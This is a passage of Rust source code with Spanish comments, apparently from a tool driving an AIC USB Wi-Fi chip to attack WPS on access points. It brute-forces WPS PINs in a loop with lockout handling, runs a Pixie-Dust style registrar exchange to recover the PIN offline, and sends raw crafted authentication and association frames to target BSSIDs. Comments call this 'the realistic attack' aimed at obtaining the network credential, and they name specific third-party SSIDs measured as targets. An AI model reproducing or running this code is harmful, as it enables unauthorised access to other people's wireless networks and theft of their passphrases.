                                )
                            };
                            if let Ok(mut f) = std::fs::OpenOptions::new()
                                .create(true)
                                .append(true)
                                .open(path)
                            {
                                let _ = f.write_all(line.as_bytes());
                            }
                        }
                        (rep, outcome)
                    }, inconclusive_retries, |rep, _outcome| {
                        wps_should_retry_inconclusive(rep)
                    });
                    final_rep = Some(r.rep);
                    r.outcome
                });
                loop_stop = Some(stop);
            }
        } else {
            // Single PIN: gate en asociación (igual que el loop). Sin asociación
            // no se envía EAPOL; se aborta con resultado honesto (cont.155).
            if assoc_status != Some(0) {
                println!(
                    "AIC_WPS_PROBE_RESULT assoc={:?} identity=0 m1=0 m2=0 pubr_len=0 m3=0 m4=0 cfg_error=None eap_fail=0 data_ap=0 m5=0 m6=0 m7=0 m8=0 cred=false eap_success=false attempts=0 loop=unassociated pin={}",
                    assoc_status,
                    if let Some(p) = &single_pin { wps_mask(p) } else { "auto".to_string() }
                );
                println!("AIC_WPS_LOOP_STOP loop=unassociated attempts=0 reason=asociacion_no_completada");
                return;
            }
            let pin = single_pin.unwrap();
            let max_m2d_retries = wps_m2d_retries();
            let retry_delay_ms = wps_m2d_retry_delay_ms();
            let mut rep = wps_pin_attempt(&h, &link, &pin, timeout);
            // 1.0.148: M2D manual -> sesión WPS nueva con el mismo PIN. No toca
            // el bucle PIN/Auto (que sigue cortando en M2D).
            let mut m2d_retries_done = 0u32;
            while wps_m2d_retry_should_continue(&rep, m2d_retries_done, max_m2d_retries) {
                m2d_retries_done += 1;
                println!(
                    "AIC_WPS_M2D_RETRY intento={} max={} pin={} cfg_error={:?}",
                    m2d_retries_done, max_m2d_retries, wps_mask(&pin), rep.cfg_error
                );
                if retry_delay_ms > 0 {
                    std::thread::sleep(Duration::from_millis(retry_delay_ms));
                }
                rep = wps_pin_attempt(&h, &link, &pin, timeout);
                keep_assoc_status(&mut assoc_status, rep.assoc_status);
            }
            rep.m2d_retries = m2d_retries_done;
            single_rep = Some(rep);
            loop_stop = None;
        }
        // PIN confirmado (M4+M6) no es PSK: el ataque realista necesita M8.
        // Reintentar la enrolación con el mismo PIN antes de declarar parcial;
        // si un reintento obtiene credencial, se promociona a `credential`.
        let confirmed_pin = match &loop_stop {
            Some(PinLoopStop::PinConfirmed { attempts, pin }) => Some((*attempts, *pin)),
            _ => None,
        };
        if let Some((confirmed_attempts, pin)) = confirmed_pin {
            for r in 0..2u64 {
                println!("AIC_WPS_PIN_RETRY pin={} attempt={}", wps_mask(&pin), confirmed_attempts + r + 1);
                let rep2 = wps_pin_attempt(&h, &link, &pin, timeout);
                keep_assoc_status(&mut assoc_status, rep2.assoc_status);
                if let Some(c) = rep2.cred.clone() {
                    final_rep = Some(rep2);
                    loop_stop = Some(PinLoopStop::Credential { attempts: confirmed_attempts + r + 1, credential: c });
                    break;
                }
            }
        }
        let default_rep = WpsAttemptReport::default();
        let rep = final_rep.as_ref().or(single_rep.as_ref()).unwrap_or(&default_rep);
        let (loop_token, attempts, stop_reason): (String, u64, Option<String>) =
            match (&loop_stop, &single_rep) {
                (Some(PinLoopStop::Credential { attempts, .. }), _) => {
                    ("credential".to_string(), *attempts, None)
                }
                (Some(PinLoopStop::Exhausted { attempts }), _) => {
                    ("exhausted".to_string(), *attempts, None)
                }
                (Some(PinLoopStop::MaxAttempts { attempts }), _) => {
                    ("max_attempts".to_string(), *attempts, None)
                }
                (Some(PinLoopStop::Locked { attempts, cfg_error }), _) => (
                    "locked".to_string(),
                    *attempts,
                    Some(format!("setup_locked cfg_error={cfg_error}")),
                ),
                (Some(PinLoopStop::PinConfirmed { attempts, pin }), _) => (
                    "pin_confirmed".to_string(),
                    *attempts,
                    Some(format!("pin_confirmed pin={}", String::from_utf8_lossy(&pin[..]))),
                ),
                (Some(PinLoopStop::Cancelled { attempts }), _) => {
                    ("cancelled".to_string(), *attempts, None)
                }
                (Some(PinLoopStop::Aborted { attempts, reason }), _) => {
                    let tok = if reason == "asociacion_no_completada" {
                        "unassociated"
                    } else {
                        "aborted"
                    };
                    (tok.to_string(), *attempts, Some(reason.clone()))
                }
                (None, Some(_)) => ("single".to_string(), 1, None),
                _ => ("aborted".to_string(), 0, Some("sin_resultado".to_string())),
            };
        let cred_got = rep.cred.is_some();
        let pin_ok = if rep.m4 && rep.m6
            && rep.first_half_rejected.is_none()
            && rep.second_half_rejected.is_none()
            && !rep.cancelled
        {
            rep.pin.map(|p| String::from_utf8_lossy(&p[..]).into_owned())
        } else {
            None
        };
        if let Some(p) = &pin_ok {
            println!("AIC_WPS_PIN={}", p);
        }
        println!(
            "AIC_WPS_PROBE_RESULT assoc={:?} identity={} m1={} m2={} pubr_len={} m3={} m4={} cfg_error={:?} eap_fail={} data_ap={} m5={} m6={} m7={} m8={} cred={} eap_success={} attempts={} loop={} pin={} pin_ok={} m2d={} m2d_retries={}",
            assoc_status,
            rep.identity,
            rep.m1,
            rep.m2,
            rep.pubr_len,
            rep.m3,
            rep.m4,
            rep.cfg_error,
            rep.eap_fail,
            rep.data_ap,
            rep.m5,
            rep.m6,
            rep.m7,
            rep.m8,
            cred_got,
            rep.eap_success,
            attempts,
            loop_token,
            if let Some(p) = &single_pin { wps_mask(p) } else { "auto".to_string() },
            pin_ok.as_deref().unwrap_or("none"),
            rep.m2d,
            rep.m2d_retries
        );
        if let Some(reason) = stop_reason {
            println!(
                "AIC_WPS_LOOP_STOP loop={} attempts={} reason={}",
                loop_token, attempts, reason
            );
        }
        return;
    }

    if md == "aic_wps_registrar" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_wps_registrar <BSSID> <freq> <ssid_hex> <pin8|pixie> [step_timeout_ms]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(2412);
        let ssid_hex = std::env::args().nth(4).unwrap_or_default();
        let ssid_bytes: Vec<u8> = (0..ssid_hex.len() / 2)
            .filter_map(|i| u8::from_str_radix(ssid_hex.get(i * 2..i * 2 + 2)?, 16).ok())
            .collect();
        let pin_raw = std::env::args().nth(5).unwrap_or_else(|| "12345670".to_string());
        let step_timeout_ms: u64 = std::env::args().nth(6).and_then(|s| s.parse().ok()).unwrap_or(15000);
        // `pin=pixie`: PIN desconocido; el placeholder solo sirve para M4 inicial
        // y la búsqueda por semilla (AIC_WPS_PIXIE_SEEDS) lo sustituye tras M3.
        let pin_digits: Vec<u32> = if pin_raw.eq_ignore_ascii_case("pixie") {
            "00000000".chars().filter_map(|c| c.to_digit(10)).collect()
        } else {
            pin_raw.chars().filter_map(|c| c.to_digit(10)).collect()
        };
        if pin_digits.len() != 8 || ssid_bytes.is_empty() || step_timeout_ms < 1000 {
            println!("AIC_WPS_REG_RESULT error=arg_inv pin={} ssid_len={}", pin_raw, ssid_bytes.len());
            return;
        }
        let mut pin = [0u8; 8];
        for (i, d) in pin_digits.iter().enumerate() {
            pin[i] = b'0' + *d as u8;
        }
        use rand::RngCore;
        let mut rng = rand::thread_rng();
        let mut sta = STA_M;
        let Some((mon_vif, chip_mac)) = bring_up_mac(&h, &mut buf, VIF_MON, None, "MM_ADD_IF(mon_wpsreg)") else {
            println!("ERROR: no se pudo crear la vif monitor (WinUSB/driver)");
            std::process::exit(3);
        };
        let sta_fw_vif = add_if_k(&h, &mut buf, VIF_STA, chip_mac, "MM_ADD_IF(sta_fw)").unwrap_or(mon_vif);
        if std::env::var("AIC_WPS_STA_MAC").ok().is_none() {
            sta = chip_mac;
        }
        let band: u8 = if freq > 3000 { 1 } else { 0 };
        // RSN del AP (solo diagnostico/log). El AssocReq usa SIEMPRE el RSN
        // generico CCMP/PSK: medido 22/12 con sagemcomDEF0, el RSN real del
        // beacon (24 B, pairwise CCMP+TKIP) en el AssocReq impedia la
        // asociacion (0 AssocResp en 3 intentos), igual que en wps_probe
        // (camino que asocia OTA: rsn=generica -> raw_assoc Some(0)).
        let mut rsn_ie: Option<Vec<u8>> = None;
        {
            let dl = Instant::now() + Duration::from_secs(6);
            let mut db = vec![0u8; RX_URB_BUF];
            while Instant::now() < dl {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                    Ok(n) => n, Err(_) => continue,
                };
                for (rf, f) in rx_frames(&db, n) {
                    let ft = (rf.fc >> 2) & 3;
                    let st = (rf.fc >> 4) & 0xf;
                    if ft == 0 && (st == 8 || st == 5) && rf.a3 == bssid && rsn_ie.is_none() {
                        if let Some(ie) = parse_rsn_ie(f) { rsn_ie = Some(ie); }
                    }
                }
                if rsn_ie.is_some() { break; }
            }
        }
        println!("AIC_WPS_REG rsn={}{}", if rsn_ie.is_some() { "del AP" } else { "generica" },
            rsn_ie.as_ref().map(|v| format!(" len={} hex={}", v.len(), v.iter().map(|b| format!("{b:02x}")).collect::<String>())).unwrap_or_default());
        let prime = dh_prime();
        let privk = loop {
            let mut rb = [0u8; 192];
            rng.fill_bytes(&mut rb);
            let v = num_bigint::BigUint::from_bytes_be(&rb);
            if v >= num_bigint::BigUint::from(2u32) && v < prime { break v; }
        };
        // Canal en vif STA + monitor ANTES de asociar (mismo orden que el
        // camino wps_probe que asocia OTA: MM_SET_CHANNEL -> IEs -> ME_MONITOR
        // con auto_reply=1 -> raw Auth/Assoc). No se captura RSN tras fijar el
        // canal: los 6 s de lectura tras ME_MONITOR se omiten a proposito.
        {
            let mut chp: Vec<u8> = vec![band, 0];
            chp.extend_from_slice(&freq.to_le_bytes());
            chp.extend_from_slice(&freq.to_le_bytes());
            chp.extend_from_slice(&0u16.to_le_bytes());
            chp.push(20); chp.push(0); chp.push(0);
            let _ = send_c(&h, &mut buf, "MM_SET_CHANNEL", MM_SET_CHANNEL_REQ, TASK_MM, &chp, MM_SET_CHANNEL_REQ + 1, 2000);
        }
        // ie_buf: RSN generico + WPS IE (enrollee)
        let generic_rsn: [u8; 20] = [0x01,0x00, 0x00,0x0f,0xac,0x04, 0x01,0x00, 0x00,0x0f,0xac,0x04,
                                     0x01,0x00, 0x00,0x0f,0xac,0x02, 0x00,0x00];
        let rsn = &generic_rsn;
        let mut ie_buf: Vec<u8> = Vec::new();
        ie_buf.push(48u8);
        ie_buf.push(rsn.len().min(255) as u8);
        ie_buf.extend_from_slice(&rsn[..rsn.len().min(255)]);
        let wps_ie = select_wps_assoc_ie(wps_assoc_ie_std_requested(), sta);
        ie_buf.extend_from_slice(&wps_ie);
        let ie_len = ie_buf.len().min(256) as u16;
        ie_buf.truncate(256);
        ie_buf.resize(256, 0);
        let wps_ie_use: Vec<u8> = wps_ie.clone();
        let assoc_ie_link: Vec<u8> = wps_ie_use.clone();
        let mon_ok = set_monitor_channel(&h, &mut buf, freq);
        println!("AIC_WPS_REG canal freq={freq} monitor={mon_ok}");
        // Raw auth/assoc (hasta 3 intentos)
        let mgmt_status = wps_tx_status(freq, false, true);
        let mut assoc_status_final: Option<u16> = None;
        for assoc_try in 1..=3u8 {
            let auth = build_aic_mgmt_frame(0x00B0, bssid, sta, bssid, &[0, 0, 1, 0, 0, 0]);
            let auth_pkt = build_aic_data_packet(&auth, mon_vif, 0xFF, mgmt_status, TXU_CNTRL_MGMT);
            let _ = send_aic_data(&h, &auth_pkt, false);
            let dl_auth = Instant::now() + Duration::from_secs(2);
            let mut db = vec![0u8; RX_URB_BUF];
            let mut auth_resp_n: u32 = 0;
            let mut mgmt_to_us: u32 = 0;
            while Instant::now() < dl_auth {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(200)) { Ok(n) => n, Err(_) => continue };
                for (rf, _) in rx_frames(&db, n) {
                    let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                    if ft == 0 && rf.a1 == sta { mgmt_to_us += 1; if st == 11 { auth_resp_n += 1; } }
                }
            }
            // AssocReq con RSN generico (nunca el real del AP: ver nota arriba)
            let assoc_req = build_aic_assoc_req_wps_ie(bssid, sta, &ssid_bytes, None, &wps_ie_use);
            let assoc_pkt = build_aic_data_packet(&assoc_req, mon_vif, 0xFF, mgmt_status, TXU_CNTRL_MGMT);
            let _ = send_aic_data(&h, &assoc_pkt, false);
            let mut assoc_ok = false;
            let mut try_status: Option<u16> = None;
            let dl_assoc = Instant::now() + Duration::from_secs(5);
            while Instant::now() < dl_assoc {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(200)) { Ok(n) => n, Err(_) => continue };
                for (rf, f) in rx_frames(&db, n) {
                    let ft = (rf.fc >> 2) & 3; let st = (rf.fc >> 4) & 0xf;
                    if ft == 0 && rf.a1 == sta && st == 1 {
                        let fixed = 24usize;
                        if f.len() >= fixed + 4 {
                            let code = u16::from_le_bytes([f[fixed+2], f[fixed+3]]);
                            try_status = Some(code);
                            if code == 0 { assoc_ok = true; }
                        } else {
                            assoc_ok = true;
                            try_status = Some(0);
                        }
                    }
                }
            }
            if assoc_ok {
                assoc_status_final = Some(0);
            } else if try_status.is_some() {
                assoc_status_final = try_status;
            }
            println!("AIC_WPS_REG raw_assoc try={} rsn=generico assoc_ok={} status={:?} auth_resp={} mgmt_to_us={}",
                assoc_try, assoc_ok, try_status, auth_resp_n, mgmt_to_us);
            if assoc_ok { break; }
            std::thread::sleep(Duration::from_millis(300));
        }
        // SM_CONNECT en vif STA (estado firmware)
        {
            let mut psm: Vec<u8> = Vec::with_capacity(320);
            psm.push(ssid_bytes.len().min(32) as u8);
            let mut ssid_arr = vec![0u8; 32];
            ssid_arr[..ssid_bytes.len().min(32)].copy_from_slice(&ssid_bytes[..ssid_bytes.len().min(32)]);
            psm.extend_from_slice(&ssid_arr);
            psm.push(0);
            psm.extend_from_slice(&bssid);
            psm.extend_from_slice(&freq.to_le_bytes());
            psm.push(band); psm.push(0); psm.push(0);
            psm.extend_from_slice(&[0u8; 3]);
            psm.extend_from_slice(&0x0000_0008u32.to_le_bytes());
            psm.extend_from_slice(&[0x88u8, 0x8E]);
            psm.extend_from_slice(&ie_len.to_le_bytes());
            psm.extend_from_slice(&3u16.to_le_bytes());
            psm.push(0); psm.push(0); psm.push(0);
            psm.push(sta_fw_vif);
            psm.extend_from_slice(&[0u8; 2]);
            psm.extend_from_slice(&ie_buf[..ie_len as usize]);
            let _ = send_c(&h, &mut buf, "SM_CONNECT_FW", SM_CONNECT_REQ, TASK_SM, &psm, SM_CONNECT_CFM, 3000);
        }
        let data_vif = mon_vif;
        let link = WpsLink {
            vif: data_vif,
            bssid,
            sta,
            ssid: ssid_bytes.clone(),
            rsn_ie: None,
            freq,
            stale: false,
            assocspoof: false,
            flood_ap: false,
            pbc: false,
            assoc_ie: assoc_ie_link,
            privk,
        };
        println!("AIC_WPS_REG start bssid={} freq={} sta={} pixie=1", mac_str(&bssid), freq, mac_str(&sta));
        let mut rep = wps_registrar_attempt(&h, &link, &pin, Duration::from_millis(step_timeout_ms));
        rep.assoc_status = assoc_status_final;
        let pixie_pin = if rep.pixie_ok {
            rep.pin.map(|p| String::from_utf8_lossy(&p[..]).into_owned()).unwrap_or_else(|| "none".to_string())
        } else {
            "none".to_string()
        };
        println!(
            "AIC_WPS_REG_RESULT assoc={:?} m1={} m2={} m3={} m4={} m5={} m6={} m7={} pixie_pin={} pixie_none={} inconclusive={:?} cancelled={}",
            rep.assoc_status, rep.m1, rep.m2, rep.m3, rep.m4, rep.m5, rep.m6, rep.m7,
            pixie_pin,
            if rep.pixie_ok { "no".to_string() } else { "sin_m7".to_string() },
            rep.inconclusive, rep.cancelled
        );
        return;
    }

    // Sonda SM_CONNECT (cont.125): asociar vía MLME del firmware (TASK_SM,
    // SM_CONNECT_REQ) en la vif STA — el firmware hace auth+assoc con ACKs
    // de hardware (la vif monitor no ACKea y los AP descartan el AssocReq
    // en silencio, medido con testigo). Control-port host (EAPOL pasa al
    // host sin cifrar). args: aic_sm_probe <BSSID> <freq> <ssid_hex>
    if md == "aic_sm_probe" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_sm_probe <BSSID> <freq> <ssid_hex>");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(2412);
        let ssid_hex = std::env::args().nth(4).unwrap_or_default();
        let ssid_bytes: Vec<u8> = (0..ssid_hex.len() / 2)
            .filter_map(|i| u8::from_str_radix(ssid_hex.get(i * 2..i * 2 + 2)?, 16).ok())
            .collect();
        if ssid_bytes.is_empty() {
            println!("AIC_SM_PROBE_RESULT error=arg_inv");
            return;
        }
        let t_start = Instant::now();
        // Sin captura monitor previa en esta sonda (cont.125): secuencia
        // mínima ADD_IF(STA) → SCANU → SM_CONNECT como el driver Linux.
        let rsn_ie: Option<Vec<u8>> = None;
        let mut db = vec![0u8; RX_URB_BUF];
        // Una sola sesión STA (sin reset intermedio monitor->STA, que borraba
        // la cache BSS; cont.154). RSN real se captura del RESULT_IND del scan.
        // init_mlme_k consulta la MAC del chip (MM_GET_MAC_ADDR) y bring_up_mac
        // la usa para ADD_IF, como rwnx_open en Linux (perm_addr del efuse).
        let mut rsn_ie_real: Option<Vec<u8>> = None;
        let Some((vif, sta)) = bring_up_mac(&h, &mut buf, VIF_STA, None, "sta") else {
            println!("ERROR: sin vif STA");
            std::process::exit(3);
        };
        println!("AIC_SM_PROBE rsn={} (t={}ms)", if rsn_ie_real.is_some() { "del AP" } else { "generica" }, t_start.elapsed().as_millis());
        let _ = rsn_ie;
        println!("AIC_SM_PROBE vif={vif} sta={} bssid={} freq={freq}", mac_str(&sta), mac_str(&bssid));
        // Sin MM_SET_FILTER: el vendor no lo manda (su CFM venía vacío, no
        // lleva status; poner 0xFFFFFFFF podía alterar el filtro de RX).
        let _ = MM_SET_FILTER_REQ;
        let band: u8 = if freq > 3000 { 1 } else { 0 };
        // (RSN ya capturada vía monitor arriba; db/rsn_ie reutilizados.)
        // Sin MM_SET_CHANNEL antes del scan: el vendor no lo manda y fijar
        // un canal aquí pelea con el barrido de canales del SCANU_START
        // (captura aic_boot.pcap, 2026-12-18).
        // SCANU_START fiel al vendor (captura aic_boot.pcap, 2026-12-18):
        // 39 canales 2.4+5 GHz en chan[] (stride 6: freq u16, band, flags,
        // tx_power, pad), bssid wildcard @352, ssid[0].length=0 @252,
        // vif@366, chan_cnt@367, ssid_cnt@368, no_cck@369, duration@372=0.
        // Fin del scan = SCANU_START_CFM (0x1001, status@0 result_cnt@2);
        // los RESULT_IND (0x1004) llevan freq@4 band@6 bssid@22 e IEs del
        // beacon/probe-resp @48. Antes se pedía 1 canal y se salía con el
        // primer RESULT_IND (3 ms): la BSS objetivo nunca entraba en la
        // caché del scanu y el MLME no asociaba (cont. 153).
        {
            const SCAN_CHANS: [u16; 39] = [
                2412, 2417, 2422, 2427, 2432, 2437, 2442, 2447, 2452, 2457, 2462, 2467, 2472, 2484,
                5180, 5200, 5220, 5240, 5260, 5280, 5300, 5320, 5500, 5520, 5540, 5560, 5580, 5600,
                5620, 5640, 5660, 5680, 5700, 5720, 5740, 5760, 5785, 5805, 5825,
            ];
            let mut target_seen = false;
            let mut target_freq = 0u16;
            let mut total_results = 0u32;
            // Pasadas hasta que la BSS objetivo entre en la caché del scanu:
            //  0..=2  wildcard 39 canales, duration=0 (como el vendor; la
            //         caché acumula entre pasadas: 1 pasada dio 16 redes y
            //         faltó "La Fory 3H", 2026-12-18 09:20)
            //  3      dirigido al SSID objetivo (ssid[0] @252, bytes @253)
            //  4      1 canal (freq) wildcard con duration=2_000_000 (dwell
            //         largo; acotado a 25 s si la unidad no es µs)
            let do_scan = std::env::var("AIC_SM_NO_SCAN").ok().as_deref() != Some("1")
                && !std::path::Path::new(r"C:\Users\Public\aic_sm_noscan.flag").exists();
            if !do_scan { println!("AIC_SM_PROBE scan OMITIDO (AIC_SM_NO_SCAN=1) (t={}ms)", t_start.elapsed().as_millis()); }
            for pass in 0..5u8 {
                if !do_scan || target_seen { break; }
                let mut sp = vec![0u8; 376];
                let mut chan_cnt = SCAN_CHANS.len() as u8;
                let mut duration = 0u32;
                let mut chan_list: &[u16] = &SCAN_CHANS;
                let mut tag = "wildcard39";
                match pass {
                    0..=2 => {}
                    3 => {
                        let l = ssid_bytes.len().min(32);
                        sp[252] = l as u8;
                        sp[253..253 + l].copy_from_slice(&ssid_bytes[..l]);
                        tag = "dirigido";
                    }
                    _ => {
                        chan_list = std::slice::from_ref(&freq);
                        chan_cnt = 1;
                        duration = 2_000_000;
                        tag = "1ch-long";
                    }
                }
                for (i, f) in chan_list.iter().enumerate() {
                    let o = i * 6;
                    sp[o..o + 2].copy_from_slice(&f.to_le_bytes()); // chan.freq
                    sp[o + 2] = if *f > 3000 { 1 } else { 0 };      // chan.band
                    sp[o + 4] = 20;                                 // chan.tx_power
                }
                sp[352..358].copy_from_slice(&[0xffu8; 6]); // bssid wildcard (vendor)
                sp[366] = vif;
                sp[367] = chan_cnt;
                sp[368] = 1; // ssid_cnt
                sp[369] = 0; // no_cck
                sp[372..376].copy_from_slice(&duration.to_le_bytes());
                println!("AIC_SM_PROBE scan pass={} tag={} chans={} dur={} (t={}ms)",
                    pass, tag, chan_cnt, duration, t_start.elapsed().as_millis());
                match send_c(&h, &mut buf, "SCANU_START", SCANU_START_REQ, TASK_SCANU, &sp, SCANU_START_CFM_ADDTIONAL, 4000) {
                    Some(p) => println!("AIC_SM_PROBE scan start CFM_ADD vif={} status={} (t={}ms)",
                        p.first().copied().unwrap_or(255), p.get(1).copied().unwrap_or(255), t_start.elapsed().as_millis()),
                    None => println!("AIC_SM_PROBE scan start SIN CFM_ADD (t={}ms)", t_start.elapsed().as_millis()),
                }
                let mut scan_results = 0u32;
                let mut scan_done = false;
                let mut result_cnt = 255u8;
                let pass_secs = if pass == 4 { 25 } else { 15 };
                let sdl = Instant::now() + Duration::from_secs(pass_secs);
                while Instant::now() < sdl {
                    let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                        Ok(n) => n, Err(_) => continue,
                    };
                    let mut off = 0usize;
                    while let Some((pkt, adv)) = urb_packet_at(&db[..n], off) {
                        if pkt.len() >= 16 {
                            let id = u16::from_le_bytes([pkt[4], pkt[5]]);
                            let plen = u16::from_le_bytes([pkt[10], pkt[11]]) as usize;
                            if id == first_msg(TASK_SCANU) + 1 && pkt.len() >= 16 + plen && plen >= 3 {
                                scan_done = true;
                                result_cnt = pkt[18];
                                println!("AIC_SM_PROBE scan done status={} result_cnt={} (t={}ms)",
                                    pkt[16], result_cnt, t_start.elapsed().as_millis());
                            }
                            if id == first_msg(TASK_SCANU) + 4 && pkt.len() >= 16 + plen && plen >= 48 {
                                scan_results += 1;
                                let prm = &pkt[16..16 + plen];
                                let f = u16::from_le_bytes([prm[4], prm[5]]);
                                let bd = prm[6];
                                let mut b = [0u8; 6];
                                b.copy_from_slice(&prm[22..28]);
                                let mut ssid = String::new();
                                let mut i = 48usize;
                                while i + 2 <= prm.len() {
                                    let elen = prm[i + 1] as usize;
                                    if i + 2 + elen > prm.len() { break; }
                                    if prm[i] == 0 {
                                        ssid = String::from_utf8_lossy(&prm[i + 2..i + 2 + elen.min(32)]).to_string();
                                        break;
                                    }
                                    i += 2 + elen;
                                }
                                if b == bssid { target_seen = true; target_freq = f; }
                                if scan_results <= 3 {
                                    println!("AIC_SM_PROBE scan raw #{} {}", scan_results, hex_str(&prm[..prm.len().min(96)]));
                                }
                                if b == bssid && rsn_ie_real.is_none() && prm.len() > 48 {
                                    // extraer RSN IE (id 48) de los IEs del RESULT_IND
                                    let ies = &prm[48..];
                                    let mut j = 0usize;
                                    while j + 2 <= ies.len() {
                                        let id = ies[j]; let el = ies[j + 1] as usize;
                                        let end = (j + 2 + el).min(ies.len());
                                        if id == 48 { rsn_ie_real = Some(ies[j + 2..end].to_vec()); break; }
                                        j = end;
                                    }
                                }
                                if scan_results <= 40 {
                                    println!("AIC_SM_PROBE scan #{} freq={} band={} bssid={} ssid={:?}{}",
                                        scan_results, f, bd, mac_str(&b), ssid,
                                        if b == bssid { "  <== OBJETIVO" } else { "" });
                                }
                            }
                        }
                        off += adv;
                    }
                    if scan_done && (target_seen || scan_results >= result_cnt as u32) { break; }
                }
                total_results += scan_results;
                println!("AIC_SM_PROBE scan pass={} results={} done={} result_cnt={} target_seen={} (t={}ms)",
                    pass, scan_results, scan_done, result_cnt, target_seen, t_start.elapsed().as_millis());
            }
            println!("AIC_SM_PROBE scan summary total={} target_seen={} target_freq={} (t={}ms)",
                total_results, target_seen, target_freq, t_start.elapsed().as_millis());
        }
        // ie_buf: RSN (IE completa) + WPS IE, como hace wpa_supplicant.
        // MEDIDO (aic_boot.pcap): el vendor asocia con el RSN genérico de
        // 20 B (PSK+AES / PSK+TKIP) → ie_len=22. Primero eso, fiel al
        // vendor; si no hay IND en 20 s se reintenta con el RSN real del
        // beacon (el que lleva los bits de PMF del AP).
        let generic_rsn: [u8; 20] = [0x01,0x00, 0x00,0x0f,0xac,0x04, 0x01,0x00, 0x00,0x0f,0xac,0x04,
                                     0x01,0x00, 0x00,0x0f,0xac,0x02, 0x00,0x00];
        // struct sm_connect_req (lmac_msg.h:2411) con alineación C natural
        // (sin packed). Verificado byte a byte contra el vendor
        // (aic_boot.pcap 2026-12-18): ssid@0, bssid@34, chan.freq@40,
        // band@42, flags@48=8, ethertype@52, ie_len@54, listen@56=3,
        // vif@61, ie_buf@64.
        let build_connect = |rsn: &[u8]| -> (Vec<u8>, u16) {
            let mut ie = vec![48u8, rsn.len().min(255) as u8];
            ie.extend_from_slice(&rsn[..rsn.len().min(255)]);
            let ie_len = ie.len().min(256) as u16;
            ie.resize(256, 0);
            let mut p: Vec<u8> = Vec::with_capacity(320);
            p.push(ssid_bytes.len().min(32) as u8);
            let mut ssid_arr = vec![0u8; 32];
            ssid_arr[..ssid_bytes.len().min(32)].copy_from_slice(&ssid_bytes[..ssid_bytes.len().min(32)]);
            p.extend_from_slice(&ssid_arr);            // @0..33
            p.push(0);                                 // pad @33 (MEDIDO vendor: bssid@34)
            p.extend_from_slice(&bssid);               // @34..40
            p.extend_from_slice(&freq.to_le_bytes());  // chan.freq @40
            p.push(band);                              // chan.band @42
            p.push(0);                                 // chan.flags @43
            p.push(0);                                 // chan.tx_power @44 (vendor=0)
            p.extend_from_slice(&[0u8; 3]);            // pad @45..48 (u32 align)
            // flags: WPA_WPA2_IN_USE(8) como el vendor en connect normal.
            p.extend_from_slice(&0x0000_0008u32.to_le_bytes()); // @48
            p.extend_from_slice(&[0x88u8, 0x8E]);      // ctrl_port_ethertype @52 (bytes vendor)
            p.extend_from_slice(&ie_len.to_le_bytes()); // @54
            p.extend_from_slice(&3u16.to_le_bytes());  // listen @56 (vendor=3)
            p.push(0);                                 // dont_wait_bcmc @58
            p.push(0);                                 // auth_type OPEN @59
            p.push(0);                                 // uapsd_queues @60
            p.push(vif);                               // vif_idx @61
            p.extend_from_slice(&[0u8; 2]);            // pad @62..64 (u32 align)
            p.extend_from_slice(&ie);                  // @64..320
            (p, ie_len)
        };
        // Re-scan dirigido 1 canal solo si el scan principal no vio el objetivo.
        // (Si ya se vio, un scan extra solo gasta tiempo y puede perder la BSS cache.)
        // AIC_SM_NO_SCAN=1 salta también este scan (prueba A/B: connect "ciego").
        if rsn_ie_real.is_none()
            && std::env::var("AIC_SM_NO_SCAN").ok().as_deref() != Some("1")
            && !std::path::Path::new(r"C:\Users\Public\aic_sm_noscan.flag").exists() {
            let mut sp = vec![0u8; 376];
            let o = 0usize;
            sp[o..o + 2].copy_from_slice(&freq.to_le_bytes());
            sp[o + 2] = if freq > 3000 { 1 } else { 0 };
            sp[o + 4] = 20;
            sp[352..358].copy_from_slice(&[0xffu8; 6]);
            let l = ssid_bytes.len().min(32);
            sp[252] = l as u8;
            sp[253..253 + l].copy_from_slice(&ssid_bytes[..l]);
            sp[366] = vif;
            sp[367] = 1;
            sp[368] = 1;
            sp[369] = 0;
            sp[372..376].copy_from_slice(&2_000_000u32.to_le_bytes());
            println!("AIC_SM_PROBE preconnect scan 1ch freq={} (t={}ms)", freq, t_start.elapsed().as_millis());
            match send_c(&h, &mut buf, "SCANU_START", SCANU_START_REQ, TASK_SCANU, &sp, SCANU_START_CFM_ADDTIONAL, 4000) {
                Some(p) => println!("AIC_SM_PROBE preconnect scan CFM status={} (t={}ms)", p.get(1).copied().unwrap_or(255), t_start.elapsed().as_millis()),
                None => println!("AIC_SM_PROBE preconnect scan SIN CFM"),
            }
            let sdl = Instant::now() + Duration::from_secs(8);
            let mut seen = false;
            let mut done = false;
            while Instant::now() < sdl {
                let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) { Ok(n) => n, Err(_) => continue };
                let mut off = 0usize;
                while let Some((pkt, adv)) = urb_packet_at(&db[..n], off) {
                    if pkt.len() >= 16 {
                        let id = u16::from_le_bytes([pkt[4], pkt[5]]);
                        let plen = u16::from_le_bytes([pkt[10], pkt[11]]) as usize;
                        if id == first_msg(TASK_SCANU) + 4 && pkt.len() >= 16 + plen && plen >= 48 {
                            let prm = &pkt[16..16 + plen];
                            let mut b = [0u8; 6]; b.copy_from_slice(&prm[22..28]);
                            if b == bssid {
                                seen = true;
                                if rsn_ie_real.is_none() && prm.len() > 48 {
                                    let ies = &prm[48..];
                                    let mut j = 0usize;
                                    while j + 2 <= ies.len() {
                                        let eid = ies[j]; let el = ies[j + 1] as usize;
                                        let end = (j + 2 + el).min(ies.len());
                                        if eid == 48 { rsn_ie_real = Some(ies[j + 2..end].to_vec()); break; }
                                        j = end;
                                    }
                                }
                                println!("AIC_SM_PROBE preconnect scan vio OBJETIVO");
                            }
                        }
                        if id == first_msg(TASK_SCANU) + 1 { done = true; }
                    }
                    off += adv;
                }
                if seen || done { break; }
            }
